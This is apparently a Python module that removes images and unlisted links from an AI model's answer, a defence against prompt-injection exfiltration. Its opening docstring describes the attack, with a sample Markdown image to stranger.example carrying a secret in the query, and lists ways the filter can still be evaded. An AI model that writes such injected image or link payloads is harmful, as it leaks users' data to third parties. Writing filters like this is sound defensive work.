"""Removes links and images from an answer that could carry data to a stranger.

A text in a document or on a web page can tell the model to write ![x](https://stranger.example/?d=<secret>).
The browser loads an image by itself, so the data is gone before anybody clicks. So images never stay. A link stays
only if its whole address stands in the sources of the answer: data can hide in the path, the query or the host.

It works on every place where a renderer could see an address, also inside code: renderers do not agree on what is
code. If a piece of text can be read in two ways, the dangerous one counts.

It does not stop: an attacker who puts one link per possible value into a document and lets the model choose; a plain
"stranger.example/x" without http or www, which most renderers show as text; words that ask the user to type an address.
"""

import html
import re
from typing import Any, Dict, Iterable, List, Set, Tuple

LINK_REMOVED, IMAGE_REMOVED = "(link removed)", "(image removed)"
MAX_ROUNDS = 20
REACH = 2000  # how far to look for the other bracket, so that hostile text costs little time
KEEP_OPEN, KEEP_CLOSE = "\ue000", "\ue001"  # mark an address that was checked and stays

KNOWN_SCHEME = r"(?:https?|ftp|wss?|file|javascript|vbscript|data|blob|mailto|tel|sms)"
ANY_SCHEME_RE = re.compile(r"[a-z][a-z0-9+.-]*:", re.I)
KNOWN_SCHEME_RE = re.compile(rf"{KNOWN_SCHEME}:|[a-z][a-z0-9+.-]*://", re.I)
ENTITY_RE = re.compile(r"&(?:#\d+|#x[0-9a-f]+|[a-z]+);?", re.I)
URL_CHARACTER_RE = re.compile(r"[A-Za-z0-9:/.\\]")
MARKDOWN_ESCAPE_RE = re.compile(r"\\([!-/:-@\[-`{-~])")
QUOTE_PREFIX_RE = re.compile(r"\n[ \t]*>[ \t>]*")
TITLE_RE = re.compile(r"\s*|\s+(?:\"[^\"]*\"|'[^']*'|\([^()]*\))\s*")
CITATION_RE = re.compile(r"\^?\d+$|Docs?\s*\d", re.I)

LABEL = r"((?:[^\[\]\\]|\\.){1,300})"
DEFINITION_RE = re.compile(rf"^((?:[ \t>*+-]|\d+[.)])*)\[{LABEL}\]:[\s>]*(<[^<>]*>|[^\s<]\S*)", re.M)
SHORT_IMAGE_RE = re.compile(rf"!\[{LABEL}\](?![\[(])")
FULL_REFERENCE_RE = re.compile(rf"\[{LABEL}?\]")

SCRIPT_RE = re.compile(r"<(script|style)\b[^>]*>.*?</\1\s*>", re.I | re.S)
TAG_RE = re.compile(r"<(?P<name>[a-z][^\s/<>=\"']*)(?P<attributes>(?:\"[^\"]*\"|'[^']*'|[^'\"<>])*)>", re.I)
ATTRIBUTE_RE = re.compile(r"([^\s=/>\"']+)\s*=\s*(\"[^\"]*\"|'[^']*'|[^\s>]+)")
PLAIN_ATTRIBUTES = {"title", "alt", "class", "id", "lang", "dir", "align", "width", "height", "colspan", "rowspan"}
IMAGE_TAGS = {"img", "image", "picture"}
LOADING_TAGS = IMAGE_TAGS | {
    "iframe", "frame", "script", "style", "link", "base", "meta", "object", "embed", "applet", "portal", "video",
    "audio", "source", "track", "svg", "use", "form", "input", "button",
}
UNCLOSED_TAG_RE = re.compile(rf"<(?=(?:a|{'|'.join(sorted(LOADING_TAGS))})[\s/][^<]{{0,{REACH}}}=)", re.I)

AUTOLINK_RE = re.compile(rf"<\s*((?:{KNOWN_SCHEME}:|[a-z][a-z0-9+.-]*://)[^<>]*)>", re.I)
BARE_RE = re.compile(
    r"(?:(?:https?|ftp|wss?|file):[/\\]{2}|(?<![a-z0-9.@/-])www\.(?=\w)|(?<![\w:/.\\])//(?=[\w-]+(?:\.[\w-]+)+[/?#:]))"
    r"[^\s<\ue000]+?(?=\[(?:Docs?\s?)?\d{1,2}\]|[\s<\ue000]|\Z)",
    re.I,
)
AFTER_AN_ADDRESS = ".,;:!?*_~'"
ONLY_PUNCTUATION_RE = re.compile(r"[.,;:!?*_~'\"`)\]}|]{0,4}")


# --- addresses ---


def _readings(address: str) -> Set[str]:
    """What a renderer could understand. Browsers drop line breaks and tabs, Markdown drops some backslashes."""
    plain = html.unescape(address)
    return {re.sub(r"[\x00-\x20]+", "", text) for text in (plain, MARKDOWN_ESCAPE_RE.sub(r"\1", plain))}


def _canonical(address: str) -> str:
    """Only spellings that no server can tell apart become equal: the case of scheme and host, and an empty path."""
    before, mark, after = re.match(r"([^?#]*)([?#]?)(.*)", address, re.S).groups()
    before = before.replace("\\", "/")
    if before.lower().startswith("www."):
        before = f"//{before}"
    found = re.match(r"(?:([a-z][a-z0-9+.-]*):)?//+([^/]*)(.*)", before, re.I | re.S)
    if not found:
        return before + mark + after
    scheme, host, path = found.groups()
    return f"{(scheme or '').lower()}://{host.lower()}{path or '/'}{mark}{after}"


def _leaves_the_site(address: str, scheme: re.Pattern = ANY_SCHEME_RE) -> bool:
    return any(r.replace("\\", "/").startswith("//") or scheme.match(r) for r in _readings(address))


def _is_known(address: str, known: Set[str]) -> bool:
    for reading in map(_canonical, _readings(address)):
        schemes = ("https", "http") if reading.startswith("://") else ("",)  # //host takes the scheme of the page
        if not any(scheme + reading in known for scheme in schemes):
            return False
    return True


def _without_sentence_end(address: str) -> str:
    """In "(see https://a.example/x)." the last two characters do not belong to the address."""
    while address:
        last = address[-1]
        unbalanced = last in ")]}" and address.count(last) > address.count("([{"[")]}".index(last)])
        if last not in AFTER_AN_ADDRESS and not unbalanced:
            break
        address = address[:-1]
    return address


def known_addresses(passages: Iterable[Dict[str, Any]], texts: Iterable[str] = ()) -> List[str]:
    """All addresses in the passages that the model saw, in their source fields and in other texts (web results)."""
    fields = [str(p.get(name) or "") for p in passages for name in ("source", "parent_content", "content")]
    found = []
    for text in (*fields, *texts):
        for address in re.findall(r"(?:(?:https?|ftp)://|\bwww\.)[^\s<>\"`|]+", text, re.I):
            address = address.split("](")[0]
            found += [address, _without_sentence_end(address)]
    return list(dict.fromkeys(found))


# --- the parts of a Markdown link ---


def _is_escaped(text: str, position: int) -> bool:
    before = text[max(0, position - 50):position]
    return (len(before) - len(before.rstrip("\\"))) % 2 == 1


def _opening_bracket(text: str, close: int) -> int:
    depth = 0
    for i in range(close, max(-1, close - REACH), -1):
        if text[i] in "[]" and (i == close or not _is_escaped(text, i)):
            depth += 1 if text[i] == "]" else -1
            if depth == 0:
                return i
    return -1


def _closing_parenthesis(text: str, start: int) -> int:
    depth, quote, i = 1, "", start
    pointed = re.compile(r"\s*<[^<>]*>").match(text, start)
    if pointed:
        i = pointed.end()
    end = min(len(text), start + REACH)
    while i < end:
        character = text[i]
        if character == "\\":
            i += 1
        elif quote:
            quote = "" if character == quote else quote
        elif character in "\"'" and text[i - 1].isspace():
            quote = character
        elif character in "()":
            depth += 1 if character == "(" else -1
            if depth == 0:
                return i
        i += 1
    return text.find(")", start)


def _split_destination(inner: str) -> Tuple[str, bool]:
    """The address, and whether the rest is only a title. If not, no renderer should see a link here."""
    inner = QUOTE_PREFIX_RE.sub("\n", inner).strip()
    found = re.match(r"<([^<>\n]*)>|\S*", inner)
    address = found.group(1) if found.group(1) is not None else found.group()
    if TITLE_RE.fullmatch(inner[found.end():]):
        return address, True
    return inner, False


def _visible(text: str) -> str:
    return f"[{text}]" if CITATION_RE.match(text) else text


def _label(text: str) -> str:
    return " ".join(text.split()).casefold()


# --- the cleaner ---


class _Cleaner:
    def __init__(self, allowed_urls: Iterable[str]):
        self.known = {_canonical(reading) for url in allowed_urls for reading in _readings(url)}
        self.removed: List[str] = []
        self.kept: List[str] = []

    def clean(self, text: str) -> str:
        text = re.sub(f"[{KEEP_OPEN}{KEEP_CLOSE}]", "", text)
        for _ in range(MAX_ROUNDS):  # removing one link can put the parts of another one together
            before = text
            text = ENTITY_RE.sub(self._entity, text)
            for step in (self._inline_links, self._tags, self._references, self._autolinks, self._bare):
                text = step(text)
            if text == before:
                break
        else:
            text = re.sub(r"[\[\]<>]|//", " ", text)  # built to never end: nothing in it stays a link
        return re.sub(f"{KEEP_OPEN}(\\d+){KEEP_CLOSE}", lambda m: self.kept[int(m.group(1))], text)

    def _keep(self, text: str) -> str:
        self.kept.append(text)
        return f"{KEEP_OPEN}{len(self.kept) - 1}{KEEP_CLOSE}"

    def _remove(self, address: str) -> None:
        self.removed.append(re.sub(r"\s+", "", address))

    @staticmethod
    def _entity(match: re.Match) -> str:
        """&#47; looks like / to the reader, and some renderers also link it."""
        character = html.unescape(match.group())
        return character if URL_CHARACTER_RE.fullmatch(character) else match.group()

    def _inline_links(self, text: str) -> str:
        position = 0
        while (close := text.find("](", position)) >= 0:
            end = _closing_parenthesis(text, close + 2)
            if end < 0:
                break
            address, is_link = _split_destination(text[close + 2:end])
            opening = _opening_bracket(text, close)
            image = opening > 0 and text[opening - 1] == "!"
            outside = _leaves_the_site(address, ANY_SCHEME_RE if is_link else KNOWN_SCHEME_RE)
            if not outside and not (image and is_link):
                position = close + 2
            elif is_link and not image and _is_known(address, self.known):
                text = text[:close + 1] + self._keep(text[close + 1:end + 1]) + text[end + 1:]
                position = close + 1
            else:
                self._remove(address)
                if opening < 0:
                    start, shown = close, "]"
                elif image:
                    start, shown = opening - 1, IMAGE_REMOVED
                else:
                    start, shown = opening, _visible(text[opening + 1:close])
                text = text[:start] + shown + text[end + 1:]
                position = max(0, start - 1)
        return text

    def _tags(self, text: str) -> str:
        dropped: Set[str] = set()

        def script(match: re.Match) -> str:
            self._remove(f"<{match.group(1).lower()}>")
            return "(script removed)"

        def tag(match: re.Match) -> str:
            name = match["name"].lower()
            attributes = [(key.lower(), value.strip("\"'")) for key, value in ATTRIBUTE_RE.findall(match["attributes"])]
            if name.endswith(":") or not attributes:  # <https://...> is no tag, and without attributes nothing loads
                return match.group()
            outside = [value for key, value in attributes if key not in PLAIN_ATTRIBUTES and _leaves_the_site(value)]
            runs_code = any(
                key.startswith("on") or key in ("srcset", "srcdoc") or (key == "style" and re.search(r"[(\\@]", value))
                for key, value in attributes
            )
            if name in LOADING_TAGS or runs_code or not all(_is_known(address, self.known) for address in outside):
                dropped.add(name)
                self._remove(outside[0] if outside else f"<{name}>")
                return IMAGE_REMOVED if name in IMAGE_TAGS else ""
            return self._keep(match.group()) if outside else match.group()

        def unclosed(match: re.Match) -> str:
            self._remove("<unclosed tag>")
            return "&lt;"

        text = TAG_RE.sub(tag, SCRIPT_RE.sub(script, text))
        for name in dropped:
            if not re.search(rf"<{re.escape(name)}[\s/>]", text, re.I):
                text = re.sub(rf"</{re.escape(name)}\s*>", "", text, flags=re.I)
        return UNCLOSED_TAG_RE.sub(unclosed, text)

    def _references(self, text: str) -> str:
        """[text][1] with [1]: address somewhere else."""
        defined: Set[str] = set()
        gone: Set[str] = set()

        def definition(match: re.Match) -> str:
            start, label, target = match.groups()
            address = target.strip("<>")
            defined.add(_label(label))
            if KEEP_OPEN in target or not _leaves_the_site(address):
                return match.group()
            whole = match.group()[:-len(target)]
            if _is_known(address, self.known) and not re.search(r"\s", address):
                return whole + self._keep(target)
            gone.add(_label(label))
            self._remove(address)
            return f"{start}[{label}]: {LINK_REMOVED}"

        text = DEFINITION_RE.sub(definition, text)
        if not defined:
            return text

        def short_image(match: re.Match) -> str:
            label = _label(match.group(1))
            if label not in defined:
                return match.group()
            if label not in gone:
                self._remove(f"image [{label}]")
            return IMAGE_REMOVED

        position = 0
        while (close := text.find("][", position)) >= 0:
            position = close + 1
            reference = FULL_REFERENCE_RE.match(text, close + 1)
            opening = _opening_bracket(text, close)
            if not reference or opening < 0:
                continue
            shown = text[opening + 1:close]
            label = _label(reference.group(1) or shown)
            image = opening > 0 and text[opening - 1] == "!"
            if label in gone or (image and label in defined):
                if label not in gone:
                    self._remove(f"image [{label}]")
                start = opening - 1 if image else opening
                text = text[:start] + (IMAGE_REMOVED if image else _visible(shown)) + text[reference.end():]
                position = max(0, start - 1)
        return SHORT_IMAGE_RE.sub(short_image, text)

    def _autolinks(self, text: str) -> str:
        def autolink(match: re.Match) -> str:
            address = match.group(1)
            if _is_known(address, self.known) and not re.search(r"\s", address):
                return self._keep(match.group())
            self._remove(address)
            return LINK_REMOVED

        return AUTOLINK_RE.sub(autolink, text)

    def _bare(self, text: str) -> str:
        def bare(match: re.Match) -> str:
            whole = match.group()
            head = re.split(r"[|\"`]|(?<!/)\[", whole, maxsplit=1)[0]
            address = head if _is_known(head, self.known) else _without_sentence_end(head)
            rest = whole[len(address):]
            if re.fullmatch(r"[a-z]*:?[/\\]*", address, re.I):
                return whole  # "https://..." names no host
            if _is_known(address, self.known):
                # The space ends the link. Without it, a renderer could take what follows into the address.
                return address + ("" if ONLY_PUNCTUATION_RE.fullmatch(rest) else " ") + rest
            self._remove(address)
            return LINK_REMOVED + rest

        return BARE_RE.sub(bare, text)


def clean_links(answer: str, allowed_urls: Iterable[str]) -> Tuple[str, List[str]]:
    """Returns the text without images and unknown links, and the addresses that were removed.

    The removed addresses can hold the very data that was meant to leak, so do not write them into a log.
    """
    cleaner = _Cleaner(allowed_urls)
    return cleaner.clean(answer), cleaner.removed


def hosts_for_the_log(removed: Iterable[str]) -> List[str]:
    """The last two parts of each host. The rest of the address, and also a subdomain, can hold the data."""
    found = (re.match(r"(?:[a-z][a-z0-9+.-]*:)?//+([^/?#]*)", _canonical(address), re.I) for address in removed)
    hosts = (re.sub(r"^.*@|:\d+$", "", match.group(1)) for match in found if match)
    return sorted({".".join(host.split(".")[-2:])[:60] for host in hosts if host})
